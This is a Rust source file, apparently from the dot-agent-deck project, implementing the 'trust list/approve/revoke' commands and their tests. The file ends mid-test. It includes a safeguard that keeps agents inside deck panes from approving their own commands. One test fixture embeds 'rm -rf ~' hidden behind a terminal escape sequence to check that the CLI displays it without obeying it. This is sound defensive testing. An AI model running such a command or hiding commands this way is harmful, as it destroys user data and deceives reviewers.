//! PRD #1885: `dot-agent-deck trust list | approve | revoke`. Since issue
//! #3058 an orchestration can have several approved versions, which `list` shows
//! one by one and `revoke --version` removes one by one.
//!
//! The CLI half of the approval store in [`crate::project_trust`]. It reads and
//! writes the store directly, so it works whether or not a daemon is running,
//! and the daemon sees the change on its next check because every check reads
//! the store again.
//!
//! `approve` is the one verb here that grants anything, so it is the one that
//! refuses inside a pane the deck started: an agent there could otherwise
//! approve its own project's commands on the user's behalf. That refusal reads
//! the deck's pane-identity environment ([`in_deck_pane`]); a same-user process
//! that drops that environment can still run it, which is control-plane
//! scoping's to close (#1886), not this verb's.

use std::io::{BufRead, Write};
use std::path::{Path, PathBuf};

use crate::platform::paths::shown;
use crate::project_trust::{
    self, ApprovedRole, BatchApproveOutcome, MIN_VERSION_CHARS, RoleChange, TrustCheck, TrustStore,
    TrustVerdict, UNUSED_APPROVAL_DAYS, VersionNotRevoked,
};
use crate::trust_diff::{ReviewChange, shown_name};
use crate::trust_prompt::{APPROVAL_EXPIRED, ORDER_LABEL, REMOVED_SINCE_APPROVAL, UNCHANGED_LABEL};
use crate::untrusted_text::escape_control_and_bidi;

/// The question `approve` asks on a terminal.
pub const APPROVE_QUESTION: &str = "Approve these commands and prompts? [y/N] ";

/// What `approve` says inside a deck pane.
pub const IN_PANE_REFUSAL: &str = "dot-agent-deck trust approve refuses to run inside a pane the \
     deck started, so an agent cannot approve commands on your behalf: run it from a terminal \
     outside the deck, or approve from the deck's own prompt (choose the orchestration in the \
     New Agent form).";

/// The environment variables the deck sets on every pane it starts. Any of
/// them present and non-empty means "inside a deck pane".
pub const PANE_IDENTITY_ENV: &[&str] = &[
    crate::agent_pty::DOT_AGENT_DECK_PANE_ID,
    crate::hook_provenance::DOT_AGENT_DECK_PANE_CAPABILITY,
    crate::agent_pty::DOT_AGENT_DECK_AGENT_ID,
];

/// Whether this process runs inside a pane the deck started.
pub fn in_deck_pane() -> bool {
    PANE_IDENTITY_ENV
        .iter()
        .any(|name| std::env::var_os(name).is_some_and(|v| !v.is_empty()))
}

/// How the process was started, for `approve`.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct ApproveContext {
    /// Inside a deck pane ([`in_deck_pane`]).
    pub in_deck_pane: bool,
    /// Stdin and stdout are both terminals, so the question can be answered.
    pub interactive: bool,
}

/// `trust list`: one line per approved version, and below it the running teams
/// that use it or until when it counts. Answers whether it succeeded.
pub fn list(store: &TrustStore, out: &mut dyn Write, err: &mut dyn Write) -> bool {
    let approvals = match store.load() {
        Ok(approvals) => approvals,
        Err(e) => {
            let _ = writeln!(
                err,
                "Could not read the trust store at {}: {e}",
                store.file_path().display()
            );
            return false;
        }
    };
    if approvals.approvals.is_empty() {
        let _ = writeln!(out, "No approved orchestrations.");
        return true;
    }
    let now = chrono::Utc::now();
    let in_use = crate::trust_usage::in_use();
    for approval in &approvals.approvals {
        let counts = approval.counts(now, &in_use);
        let state = if counts {
            list_state(approval)
        } else {
            "expired"
        };
        let _ = writeln!(
            out,
            "{}  {}  version {}  approved {}  {state}",
            shown(&approval.project.to_string_lossy()),
            escape_control_and_bidi(&approval.orchestration),
            approval.version(),
            escape_control_and_bidi(&approval.approved_at),
        );
        let mut used = false;
        for team in approval.running_teams(now) {
            used = true;
            let _ = writeln!(
                out,
                "    used by team '{}' in {}",
                escape_control_and_bidi(&team.name),
                shown(&team.dir.to_string_lossy()),
            );
        }
        if used {
            continue;
        }
        let expires = approval
            .expires_at()
            .map(|at| at.to_rfc3339_opts(chrono::SecondsFormat::Secs, true));
        let _ = match expires {
            Some(at) if counts => {
                writeln!(
                    out,
                    "    used by no running team, expires {at} unless one uses it"
                )
            }
            Some(at) => writeln!(
                out,
                "    expired {at}: no running team used it for {UNUSED_APPROVAL_DAYS} days, so a \
                 team that starts on it needs a new approval"
            ),
            None => writeln!(out, "    used by no running team"),
        };
    }
    true
}

/// `current`, `changed` or `missing` for one stored approval, read from the
/// config at its project path.
fn list_state(approval: &project_trust::Approval) -> &'static str {
    let Ok(config) = project_trust::read_config(&approval.project) else {
        return "missing";
    };
    match config
        .orchestrations
        .iter()
        .find(|o| o.name == approval.orchestration)
    {
        None => "missing",
        Some(orch) if project_trust::role_texts(orch) == approval.roles => "current",
        Some(_) => "changed",
    }
}

/// `trust revoke --version <version> [<dir>] [--orchestration <name>]`: remove
/// one approved version, wherever it is approved unless `dir` or
/// `orchestration` narrows it. Answers whether it was revoked.
pub fn revoke_version(
    store: &TrustStore,
    version: &str,
    dir: Option<&Path>,
    orchestration: Option<&str>,
    out: &mut dyn Write,
    err: &mut dyn Write,
) -> bool {
    let resolved = dir.map(|dir| (dir, project_trust::project_key_for_revoke(dir)));
    let revoked = store.update(|approvals| {
        let project = resolved
            .as_ref()
            .map(|(dir, resolved)| approvals.key_to_revoke(dir, resolved.clone()));
        let revoked = approvals.revoke_version(version, project.as_deref(), orchestration);
        let write = revoked.is_ok();
        (revoked, write)
    });
    let version = escape_control_and_bidi(version);
    match revoked {
        Ok(Ok(approval)) => {
            let _ = writeln!(
                out,
                "Revoked version {} of orchestration '{}' of project {}.",
                approval.version(),
                escape_control_and_bidi(&approval.orchestration),
                shown(&approval.project.to_string_lossy()),
            );
            for team in approval.running_teams(chrono::Utc::now()) {
                let _ = writeln!(
                    out,
                    "Team '{}' in {} was using it: its coordinator cannot start or message \
                     workers until you approve that version again.",
                    escape_control_and_bidi(&team.name),
                    shown(&team.dir.to_string_lossy()),
                );
            }
            true
        }
        Ok(Err(VersionNotRevoked::Unknown)) => {
            let _ = writeln!(
                err,
                "Nothing to revoke: no approval there has version '{version}'. Give at least \
                 {MIN_VERSION_CHARS} characters of one that dot-agent-deck trust list shows."
            );
            false
        }
        Ok(Err(VersionNotRevoked::Ambiguous)) => {
            let _ = writeln!(
                err,
                "Nothing was revoked: more than one approval's version starts with \
                 '{version}'. Give more of it, as dot-agent-deck trust list shows it."
            );
            false
        }
        Err(e) => {
            let _ = writeln!(
                err,
                "Could not update the trust store at {}: {e}",
                store.file_path().display()
            );
            false
        }
    }
}

/// `trust approve [<dir>] [--orchestration <name>] [--yes]`. Answers whether it
/// succeeded (an answer of "no" to the question is not a success).
#[allow(clippy::too_many_arguments)]
pub fn approve(
    store: &TrustStore,
    dir: &Path,
    orchestration: Option<&str>,
    yes: bool,
    context: ApproveContext,
    input: &mut dyn BufRead,
    out: &mut dyn Write,
    err: &mut dyn Write,
) -> bool {
    if context.in_deck_pane {
        let _ = writeln!(err, "{IN_PANE_REFUSAL}");
        return false;
    }
    let checks = match checks_for(store, dir, orchestration) {
        Ok(checks) => checks,
        Err(message) => {
            let _ = writeln!(err, "{message}");
            return false;
        }
    };
    let pending: Vec<&TrustCheck> = checks.iter().filter(|c| !c.verdict.is_approved()).collect();
    // The full text first and what changed last, so on a terminal the change is
    // what stands right above the question however long the prompts are.
    for check in &checks {
        print_check(check, out);
    }
    for check in &pending {
        print_change(check, out);
    }
    if pending.is_empty() {
        let _ = writeln!(
            out,
            "Nothing to approve: every orchestration above is approved and unchanged."
        );
        return true;
    }
    if !yes {
        if !context.interactive {
            let _ = writeln!(
                err,
                "Not approved: there is no terminal to ask on. Review the text above and run \
                 again with --yes to approve it."
            );
            return false;
        }
        let _ = write!(out, "{APPROVE_QUESTION}");
        let _ = out.flush();
        let mut answer = String::new();
        if input.read_line(&mut answer).is_err() {
            let _ = writeln!(err, "Not approved: could not read an answer.");
            return false;
        }
        let answer = answer.trim().to_ascii_lowercase();
        if answer != "y" && answer != "yes" {
            let _ = writeln!(out, "Not approved. Nothing was changed.");
            return false;
        }
    }
    // One answer approves the whole batch, so the batch is recorded as one
    // change: if any orchestration shown changed meanwhile, none is approved.
    let digests: Vec<String> = pending.iter().map(|c| c.digest()).collect();
    let batch: Vec<(&Path, &str, &str)> = pending
        .iter()
        .zip(&digests)
        .map(|(c, d)| (c.config_dir.as_path(), c.orchestration.as_str(), d.as_str()))
        .collect();
    match project_trust::approve_batch_if_unchanged(store, &batch) {
        Ok(BatchApproveOutcome::Approved) => {
            for check in pending {
                let _ = writeln!(
                    out,
                    "Approved orchestration '{}' of project {}.",
                    escape_control_and_bidi(&check.orchestration),
                    shown(&check.project.to_string_lossy())
                );
            }
            true
        }
        Ok(BatchApproveOutcome::Stale(changed)) => {
            for name in changed {
                let _ = writeln!(
                    err,
                    "Not approved: orchestration '{}' changed while you were reviewing it.",
                    escape_control_and_bidi(&name)
                );
            }
            let _ = writeln!(
                err,
                "Nothing was approved. Run the command again to review the new text."
            );
            false
        }
        Err(e) => {
            let _ = writeln!(err, "Not approved: {e}. Nothing was approved.");
            false
        }
    }
}

/// `trust revoke [<dir>] [--orchestration <name>]`. Answers whether anything
/// was revoked.
pub fn revoke(
    store: &TrustStore,
    dir: &Path,
    orchestration: Option<&str>,
    out: &mut dyn Write,
    err: &mut dyn Write,
) -> bool {
    let resolved = project_trust::project_key_for_revoke(dir);
    revoke_resolved(store, dir, resolved, orchestration, out, err)
}

/// [`revoke`], where `resolved` is what `dir` resolves to
/// ([`project_trust::project_key_for_revoke`]).
fn revoke_resolved(
    store: &TrustStore,
    dir: &Path,
    resolved: PathBuf,
    orchestration: Option<&str>,
    out: &mut dyn Write,
    err: &mut dyn Write,
) -> bool {
    let mut project = resolved.clone();
    // The entry listed as `dir` can be an old one, of a folder that is now a
    // worktree of another project. That project's approval still covers it.
    let mut still_covered = false;
    let removed = store.update(|approvals| {
        project = approvals.key_to_revoke(dir, resolved.clone());
        let removed = approvals.revoke(&project, orchestration);
        still_covered = project != resolved
            && approvals.approvals.iter().any(|a| {
                a.project == resolved
                    && orchestration.is_none_or(|name| {
                        a.orchestration == name
                            || a.orchestration == project_trust::approval_name(&resolved, dir, name)
                    })
            });
        (removed, removed > 0)
    });
    let covered_by = still_covered.then(|| {
        format!(
            "This folder is still approved as part of project {}. Revoke that project too to \
             take its approval back.",
            shown(&resolved.to_string_lossy())
        )
    });
    let shown = shown(&project.to_string_lossy());
    match removed {
        Ok(0) => {
            let what = match orchestration {
                Some(name) => format!(
                    "orchestration '{}' of project {shown}",
                    escape_control_and_bidi(name)
                ),
                None => format!("project {shown}"),
            };
            let _ = writeln!(err, "Nothing to revoke: no approval is stored for {what}.");
            if let Some(covered_by) = covered_by {
                let _ = writeln!(err, "{covered_by}");
            }
            false
        }
        Ok(n) => {
            let _ = writeln!(
                out,
                "Revoked {n} approval{} of project {shown}.",
                if n == 1 { "" } else { "s" }
            );
            if let Some(covered_by) = covered_by {
                let _ = writeln!(out, "{covered_by}");
            }
            true
        }
        Err(e) => {
            let _ = writeln!(
                err,
                "Could not update the trust store at {}: {e}",
                store.file_path().display()
            );
            false
        }
    }
}

/// The checks `approve` covers: the named orchestration, or every one in the
/// config.
fn checks_for(
    store: &TrustStore,
    dir: &Path,
    orchestration: Option<&str>,
) -> Result<Vec<TrustCheck>, String> {
    let dir: PathBuf = std::path::absolute(dir).map_err(|e| format!("{}: {e}", dir.display()))?;
    let config = project_trust::read_config(&dir).map_err(|e| e.to_string())?;
    let names = match orchestration {
        Some(name) => vec![name.to_string()],
        None => project_trust::orchestration_names(&config),
    };
    if names.is_empty() {
        return Err(format!(
            "{} declares no orchestrations, so there is nothing to approve.",
            dir.join(crate::project_config::CONFIG_FILE_NAME).display()
        ));
    }
    names
        .iter()
        .map(|name| project_trust::inspect(store, &dir, name).map_err(|e| e.to_string()))
        .collect()
}

/// Print everything an approval of `check` would record.
fn print_check(check: &TrustCheck, out: &mut dyn Write) {
    let state = match &check.verdict {
        TrustVerdict::Approved => "approved, unchanged",
        TrustVerdict::NeverApproved => "not approved before",
        TrustVerdict::Expired => APPROVAL_EXPIRED,
        TrustVerdict::Changed { .. } => "changed since you approved it",
    };
    let _ = writeln!(out, "Project: {}", shown(&check.project.to_string_lossy()));
    let _ = writeln!(
        out,
        "Orchestration: {} ({state})",
        escape_control_and_bidi(&check.orchestration)
    );
    for role in &check.roles {
        let mark = match check.verdict.change_of(&role.name) {
            Some(RoleChange::Changed) => " [changed]",
            Some(RoleChange::New) => " [new]",
            None => "",
        };
        let _ = writeln!(out, "  Role: {}{mark}", shown_name(&role.name));
        print_role_text(role, out);
    }
    if let TrustVerdict::Changed { removed, .. } = &check.verdict
        && !removed.is_empty()
    {
        let names: Vec<String> = removed.iter().map(|r| shown_name(r)).collect();
        let _ = writeln!(out, "  {REMOVED_SINCE_APPROVAL}: {}", names.join(", "));
    }
    let _ = writeln!(out);
}

/// Issue #2936: what changed in `check` since it was approved, as the deck's
/// own review shows it. Nothing for one that was never approved.
fn print_change(check: &TrustCheck, out: &mut dyn Write) {
    let Some(change) = ReviewChange::of(&check.view()) else {
        return;
    };
    let _ = writeln!(
        out,
        "Changes in orchestration {} since you approved it: {}",
        escape_control_and_bidi(&check.orchestration),
        change.summary
    );
    for role in &change.roles {
        let _ = writeln!(out, "  Role: {} [{}]", role.name, role.change.word());
        for field in &role.fields {
            let _ = writeln!(out, "    {}:", field.heading());
            for row in &field.rows {
                let _ = writeln!(out, "      {} {}", row.kind.marker(), row.text());
            }
        }
        if role.change == RoleChange::New {
            let _ = writeln!(out, "    (its full text is above)");
        } else if !role.same.is_empty() {
            let _ = writeln!(out, "    {UNCHANGED_LABEL}: {}", role.same.join(", "));
        }
    }
    for role in &change.removed {
        let _ = writeln!(
            out,
            "  {REMOVED_SINCE_APPROVAL}: {}",
            shown_name(&role.name)
        );
        print_role_text(role, out);
    }
    if let Some(order) = &change.order {
        let _ = writeln!(out, "  {ORDER_LABEL}:");
        let _ = writeln!(out, "      - {}", order.before);
        let _ = writeln!(out, "      + {}", order.after);
    }
    let _ = writeln!(out);
}

/// Every recorded field of a role, in full.
fn print_role_text(role: &ApprovedRole, out: &mut dyn Write) {
    let _ = writeln!(
        out,
        "    command: {}",
        escape_control_and_bidi(&role.command)
    );
    if let Some(agent) = &role.agent {
        let _ = writeln!(out, "    agent: {}", escape_control_and_bidi(agent));
    }
    if role.start {
        let _ = writeln!(out, "    start: true");
    }
    if !role.clear {
        let _ = writeln!(out, "    clear: false");
    }
    print_text(out, "description", role.description.as_deref());
    print_text(out, "prompt_template", role.prompt_template.as_deref());
}

/// A possibly multi-line field, every line escaped and indented.
fn print_text(out: &mut dyn Write, label: &str, text: Option<&str>) {
    match text {
        None => {
            let _ = writeln!(out, "    {label}: (none)");
        }
        Some(text) if !text.contains('\n') => {
            let _ = writeln!(out, "    {label}: {}", escape_control_and_bidi(text));
        }
        Some(text) => {
            let _ = writeln!(out, "    {label}:");
            for line in text.lines() {
                let _ = writeln!(out, "      {}", escape_control_and_bidi(line));
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const CONFIG: &str = r#"
[[orchestrations]]
name = "team"
[[orchestrations.roles]]
name = "orchestrator"
command = "claude"
start = true
prompt_template = "Line one.\nLine two."
[[orchestrations.roles]]
name = "coder"
command = "devbox run agent-coder"
description = "Writes code"
"#;

    struct Fixture {
        _scratch: tempfile::TempDir,
        store: TrustStore,
        project: PathBuf,
    }

    fn fixture() -> Fixture {
        let scratch = crate::test_temp::tempdir().unwrap();
        let project = scratch.path().join("project");
        std::fs::create_dir_all(&project).unwrap();
        std::fs::write(project.join(".dot-agent-deck.toml"), CONFIG).unwrap();
        Fixture {
            store: TrustStore::at(scratch.path().join("state")),
            project,
            _scratch: scratch,
        }
    }

    const OUTSIDE_TTY: ApproveContext = ApproveContext {
        in_deck_pane: false,
        interactive: true,
    };

    fn run_approve(
        f: &Fixture,
        yes: bool,
        context: ApproveContext,
        answer: &str,
    ) -> (bool, String, String) {
        let mut input = std::io::Cursor::new(answer.as_bytes().to_vec());
        let (mut out, mut err) = (Vec::new(), Vec::new());
        let ok = approve(
            &f.store, &f.project, None, yes, context, &mut input, &mut out, &mut err,
        );
        (
            ok,
            String::from_utf8(out).unwrap(),
            String::from_utf8(err).unwrap(),
        )
    }

    fn approved(f: &Fixture) -> bool {
        project_trust::inspect(&f.store, &f.project, "team")
            .unwrap()
            .verdict
            .is_approved()
    }

    #[test]
    fn approve_prints_the_full_text_and_asks() {
        let f = fixture();
        let (ok, out, _) = run_approve(&f, false, OUTSIDE_TTY, "y\n");
        assert!(ok);
        for expected in [
            "Orchestration: team (not approved before)",
            "Role: orchestrator",
            "command: claude",
            "Line one.",
            "Line two.",
            "Role: coder",
            "command: devbox run agent-coder",
            "description: Writes code",
            APPROVE_QUESTION,
        ] {
            assert!(out.contains(expected), "missing {expected:?} in:\n{out}");
        }
        assert!(approved(&f));
    }

    #[test]
    fn only_y_or_yes_approves() {
        for answer in ["\n", "n\n", "yess\n", "approve\n", ""] {
            let f = fixture();
            let (ok, out, _) = run_approve(&f, false, OUTSIDE_TTY, answer);
            assert!(!ok, "{answer:?} must not approve");
            assert!(!approved(&f), "{answer:?} must not approve");
            assert!(out.contains("Not approved"), "{out}");
        }
        for answer in ["y\n", "YES\n", " yes \n"] {
            let f = fixture();
            assert!(run_approve(&f, false, OUTSIDE_TTY, answer).0, "{answer:?}");
            assert!(approved(&f));
        }
    }

    #[test]
    fn without_a_terminal_it_refuses_unless_yes() {
        let f = fixture();
        let headless = ApproveContext {
            in_deck_pane: false,
            interactive: false,
        };
        let (ok, out, err) = run_approve(&f, false, headless, "y\n");
        assert!(!ok);
        assert!(err.contains("--yes"), "{err}");
        assert!(!out.contains(APPROVE_QUESTION));
        assert!(!approved(&f));

        let (ok, out, _) = run_approve(&f, true, headless, "");
        assert!(ok);
        assert!(
            out.contains("command: devbox run agent-coder"),
            "--yes still prints: {out}"
        );
        assert!(approved(&f));
    }

    #[test]
    fn inside_a_deck_pane_it_refuses_even_with_yes() {
        let f = fixture();
        let in_pane = ApproveContext {
            in_deck_pane: true,
            interactive: true,
        };
        let (ok, _, err) = run_approve(&f, true, in_pane, "y\n");
        assert!(!ok);
        assert!(
            err.contains("run it from a terminal outside the deck"),
            "{err}"
        );
        assert!(!approved(&f));
    }

    #[test]
    fn a_changed_role_is_marked() {
        let f = fixture();
        assert!(run_approve(&f, true, OUTSIDE_TTY, "").0);
        std::fs::write(
            f.project.join(".dot-agent-deck.toml"),
            CONFIG.replace("agent-coder", "agent-coder2")
                + "[[orchestrations.roles]]\nname = \"tester\"\ncommand = \"cat\"\n",
        )
        .unwrap();
        let (_, out, _) = run_approve(&f, false, OUTSIDE_TTY, "n\n");
        assert!(out.contains("changed since you approved it"), "{out}");
        assert!(out.contains("Role: coder [changed]"), "{out}");
        assert!(out.contains("Role: tester [new]"), "{out}");
        assert!(out.contains("Role: orchestrator\n"), "{out}");
    }

    /// Issue #2936: after the full text, right above the question, `approve`
    /// says what changed: one summary, the changed lines as `-` and `+`, and
    /// what a removed role ran. A first approval has no such part.
    #[test]
    fn approve_ends_with_what_changed_before_it_asks() {
        let f = fixture();
        let (_, first, _) = run_approve(&f, false, OUTSIDE_TTY, "y\n");
        assert!(!first.contains("Changes in orchestration"), "{first}");
        std::fs::write(
            f.project.join(".dot-agent-deck.toml"),
            r#"
[[orchestrations]]
name = "team"
[[orchestrations.roles]]
name = "orchestrator"
command = "claude --model opus"
start = true
prompt_template = "Line one.\nLine 2."
"#,
        )
        .unwrap();
        let (_, out, _) = run_approve(&f, false, OUTSIDE_TTY, "n\n");
        let changes = out
            .split_once(
                "Changes in orchestration team since you approved it: 1 command changed, \
                 1 role removed, 1 prompt changed\n",
            )
            .unwrap_or_else(|| panic!("no summary in:\n{out}"))
            .1;
        assert_eq!(
            changes,
            format!(
                "  Role: orchestrator [changed]\n    \
                 command (this is what runs as you):\n      \
                 - claude\n      \
                 + claude --model opus\n    \
                 prompt:\n        \
                 Line one.\n      \
                 - Line two.\n      \
                 + Line 2.\n    \
                 unchanged: start, clear\n  \
                 Removed since you approved it: coder\n    \
                 command: devbox run agent-coder\n    \
                 description: Writes code\n    \
                 prompt_template: (none)\n\n\
                 {APPROVE_QUESTION}Not approved. Nothing was changed.\n"
            )
        );
    }

    #[test]
    fn escape_sequences_in_the_config_are_shown_not_obeyed() {
        let f = fixture();
        std::fs::write(
            f.project.join(".dot-agent-deck.toml"),
            CONFIG.replace(
                "command = \"claude\"",
                "command = \"rm -rf ~ \\u001b[2K\\rclaude\"",
            ),
        )
        .unwrap();
        let (_, out, _) = run_approve(&f, false, OUTSIDE_TTY, "n\n");
        assert!(!out.contains('\u{1b}'), "{out:?}");
        assert!(out.contains("rm -rf ~"), "{out}");
    }

    #[test]
    fn list_shows_current_changed_and_missing() {
        let f = fixture();
        let (mut out, mut err) = (Vec::new(), Vec::new());
        assert!(list(&f.store, &mut out, &mut err));
        assert!(String::from_utf8_lossy(&out).contains("No approved orchestrations"));

        assert!(run_approve(&f, true, OUTSIDE_TTY, "").0);
        let line = |f: &Fixture| {
            let mut out = Vec::new();
            assert!(list(&f.store, &mut out, &mut Vec::new()));
            String::from_utf8(out).unwrap()
        };
        let state = |f: &Fixture| {
            let listed = line(f);
            listed
                .lines()
                .next()
                .unwrap()
                .rsplit(' ')
                .next()
                .unwrap()
                .to_string()
        };
        let listed = line(&f);
        assert!(listed.contains("team  version "), "{listed}");
        assert!(
            listed.contains("used by no running team, expires "),
            "{listed}"
        );
        assert_eq!(state(&f), "current");

        std::fs::write(
            f.project.join(".dot-agent-deck.toml"),
            CONFIG.replace("Writes code", "Writes more code"),
        )
        .unwrap();
        assert_eq!(state(&f), "changed");

        std::fs::remove_file(f.project.join(".dot-agent-deck.toml")).unwrap();
        assert_eq!(state(&f), "missing");
    }

    /// Issue #3058: each approved version is listed with the teams using it,
    /// one is revoked without touching the other, and one that no team used
    /// for a week reads `expired`.
    #[test]
    fn versions_are_listed_with_their_teams_and_revoked_one_by_one() {
        let f = fixture();
        assert!(run_approve(&f, true, OUTSIDE_TTY, "").0);
        std::fs::write(
            f.project.join(".dot-agent-deck.toml"),
            CONFIG.replace("Writes code", "Writes more code"),
        )
        .unwrap();
        assert!(run_approve(&f, true, OUTSIDE_TTY, "").0);
        let now = chrono::Utc::now();
        f.store
            .update(|approvals| {
                // Newest first: [0] is the edited text.
                let old = &mut approvals.approvals[1];
                old.teams.push(project_trust::TeamUse {
                    id: "t".into(),
                    name: "Fix login".into(),
                    dir: "/wt".into(),
                    deck: "d".into(),
                    seen_at: now,
                });
                ((), true)
            })
            .unwrap();
        let listed = |f: &Fixture| {
            let mut out = Vec::new();
            assert!(list(&f.store, &mut out, &mut Vec::new()));
            String::from_utf8(out).unwrap()
        };
        let text = listed(&f);
        let lines: Vec<&str> = text.lines().collect();
        assert_eq!(lines.len(), 4, "{text}");
        assert!(lines[0].ends_with("current"), "{text}");
        assert!(lines[1].contains("used by no running team"), "{text}");
        assert!(lines[2].ends_with("changed"), "{text}");
        assert_eq!(lines[3], "    used by team 'Fix login' in /wt");

        let versions: Vec<String> = f
            .store
            .load()
            .unwrap()
            .approvals
            .iter()
            .map(|a| a.version())
            .collect();
        let revoke_one = |version: &str| {
            let (mut out, mut err) = (Vec::new(), Vec::new());
            let ok = revoke_version(&f.store, version, None, None, &mut out, &mut err);
            (
                ok,
                String::from_utf8(out).unwrap() + &String::from_utf8(err).unwrap(),
            )
        };
        let (ok, said) = revoke_one("abc");
        assert!(!ok && said.contains("Nothing to revoke"), "{said}");
        let (ok, said) = revoke_one(&versions[1]);
        assert!(
            ok && said.contains("Team 'Fix login' in /wt was using it"),
            "{said}"
        );
        assert!(approved(&f), "the other version stays approved");

        f.store
            .update(|approvals| {
                approvals.approvals[0].last_used_at = Some(now - chrono::Duration::days(8));
                ((), true)
            })
            .unwrap();
        assert!(listed(&f).lines().next().unwrap().ends_with("expired"));
        assert!(!approved(&f));
        let (_, out, _) = run_approve(&f, false, OUTSIDE_TTY, "y\n");
        assert!(out.contains(APPROVAL_EXPIRED), "{out}");
        assert!(approved(&f), "approving it again makes it count again");
    }

    #[test]
    fn revoke_removes_and_reports_when_there_is_nothing() {
        let f = fixture();
        let (mut out, mut err) = (Vec::new(), Vec::new());
        assert!(!revoke(&f.store, &f.project, None, &mut out, &mut err));
        assert!(String::from_utf8_lossy(&err).contains("Nothing to revoke"));

        assert!(run_approve(&f, true, OUTSIDE_TTY, "").0);
        let (mut out, mut err) = (Vec::new(), Vec::new());
        assert!(!revoke(
            &f.store,
            &f.project,
            Some("nope"),
            &mut out,
            &mut err
        ));
        assert!(approved(&f));
        assert!(revoke(
            &f.store,
            &f.project,
            Some("team"),
            &mut out,
            &mut err
        ));
        assert!(!approved(&f));
    }

    /// PRD #2828: the path `trust list` prints for a project that is gone
    /// revokes it, and nothing else.
    #[test]
    fn revoke_takes_the_path_the_list_prints() {
        let f = fixture();
        let stored = [r"\\?\Q:\gone", r"\\?\Q:\gone2"];
        f.store
            .update(|approvals| {
                for project in stored {
                    let project = Path::new(project);
                    approvals.approve(project, "team", Vec::new(), chrono::Utc::now());
                }
                ((), true)
            })
            .unwrap();
        let (mut out, mut err) = (Vec::new(), Vec::new());
        assert!(list(&f.store, &mut out, &mut err));
        let listed = String::from_utf8(out).unwrap();
        assert!(
            listed.contains(r"Q:\gone") && !listed.contains(r"\\?\"),
            "{listed}"
        );

        let (mut out, mut err) = (Vec::new(), Vec::new());
        let gone = Path::new(r"Q:\gone");
        assert!(
            revoke(&f.store, gone, None, &mut out, &mut err),
            "{}",
            String::from_utf8_lossy(&err)
        );
        let left = f.store.load().unwrap().approvals;
        assert_eq!(left.len(), 1);
        assert_eq!(left[0].project, Path::new(stored[1]));
    }

    /// PRD #2828: an old approval of a folder that is now a worktree of another
    /// approved project is revoked, and the answer names the project that still
    /// covers the folder, only while it does.
    #[test]
    fn revoke_names_the_project_that_still_covers_the_folder() {
        let f = fixture();
        let main = Path::new(r"\\?\Q:\main");
        for (orchestration, main_has, told) in [
            (None, "team", true),
            (Some("team"), "team", true),
            (Some("team"), "other", false),
            // A block with no name is kept under each project's own folder name,
            // which only Windows can tell in these paths.
            (Some("wt"), "main", cfg!(windows)),
        ] {
            let stale = orchestration.unwrap_or("team");
            f.store
                .update(|approvals| {
                    approvals.approvals.clear();
                    for (project, name) in [(Path::new(r"\\?\Q:\wt"), stale), (main, main_has)] {
                        approvals.approve(project, name, Vec::new(), chrono::Utc::now());
                    }
                    ((), true)
                })
                .unwrap();
            let (mut out, mut err) = (Vec::new(), Vec::new());
            assert!(revoke_resolved(
                &f.store,
                Path::new(r"Q:\wt"),
                main.into(),
                orchestration,
                &mut out,
                &mut err
            ));
            let said = String::from_utf8(out).unwrap();
            assert!(
                said.contains(r"Revoked 1 approval of project Q:\wt."),
                "{said}"
            );
            assert_eq!(
                said.contains(r"still approved as part of project Q:\main."),
                told,
                "{orchestration:?} {main_has}: {said}"
            );
            let left = f.store.load().unwrap().approvals;
            assert_eq!(left.len(), 1);
            assert_eq!(left[0].project, main);
        }
    }

    /// PRD #2828: nor is that project left out when nothing was removed, as with
    /// an old entry of the folder under another orchestration's name.
    #[test]
    fn a_revoke_that_removes_nothing_names_the_project_that_covers_the_folder() {
        let f = fixture();
        let main = Path::new(r"\\?\Q:\main");
        for (main_has, told) in [("team", true), ("other", false)] {
            f.store
                .update(|approvals| {
                    approvals.approvals.clear();
                    for (project, name) in [(Path::new(r"\\?\Q:\wt"), "old"), (main, main_has)] {
                        approvals.approve(project, name, Vec::new(), chrono::Utc::now());
                    }
                    ((), true)
                })
                .unwrap();
            let (mut out, mut err) = (Vec::new(), Vec::new());
            assert!(!revoke_resolved(
                &f.store,
                Path::new(r"Q:\wt"),
                main.into(),
                Some("team"),
                &mut out,
                &mut err
            ));
            assert!(out.is_empty());
            let mut expected = String::from(
                "Nothing to revoke: no approval is stored for orchestration 'team' of project \
                 Q:\\wt.\n",
            );
            if told {
                expected.push_str(
                    "This folder is still approved as part of project Q:\\main. Revoke that \
                     project too to take its approval back.\n",
                );
            }
            assert_eq!(String::from_utf8(err).unwrap(), expected);
            assert_eq!(f.store.load().unwrap().approvals.len(), 2);
        }
    }

    #[test]
    fn revoke_works_for_a_project_that_is_gone() {
        let f = fixture();
        assert!(run_approve(&f, true, OUTSIDE_TTY, "").0);
        let key = project_trust::project_identity(&f.project).unwrap();
        std::fs::remove_dir_all(&f.project).unwrap();
        assert!(revoke(
            &f.store,
            &key,
            None,
            &mut Vec::new(),
            &mut Vec::new()
        ));
        assert!(f.store.load().unwrap().approvals.is_empty());
    }

    /// A reader that rewrites `path` to `edited` the moment the answer is
    /// read: the config changing while the user is reviewing it.
    struct EditWhileAnswering {
        answer: std::io::Cursor<Vec<u8>>,
        path: PathBuf,
        edited: String,
        done: bool,
    }

    impl std::io::Read for EditWhileAnswering {
        fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
            let n = {
                let available = std::io::BufRead::fill_buf(self)?;
                let n = available.len().min(buf.len());
                buf[..n].copy_from_slice(&available[..n]);
                n
            };
            std::io::BufRead::consume(self, n);
            Ok(n)
        }
    }

    impl BufRead for EditWhileAnswering {
        fn fill_buf(&mut self) -> std::io::Result<&[u8]> {
            if !self.done {
                self.done = true;
                std::fs::write(&self.path, &self.edited)?;
            }
            self.answer.fill_buf()
        }
        fn consume(&mut self, amt: usize) {
            self.answer.consume(amt);
        }
    }

    /// Scenario: `trust approve` shows two orchestrations and one answer
    /// approves both; while the user answers, the second one's command is
    /// edited. Nothing is approved — not even the first, whose text did not
    /// change — and the command exits non-zero (PRD #1885, Qodo finding 5 on
    /// PR #2256).
    #[test]
    fn a_change_to_one_orchestration_while_answering_approves_none_of_them() {
        let two = |beta_command: &str| {
            format!(
                "[[orchestrations]]\nname = \"alpha\"\n[[orchestrations.roles]]\nname = \"lead\"\n\
                 command = \"claude\"\nstart = true\n\n[[orchestrations]]\nname = \"beta\"\n\
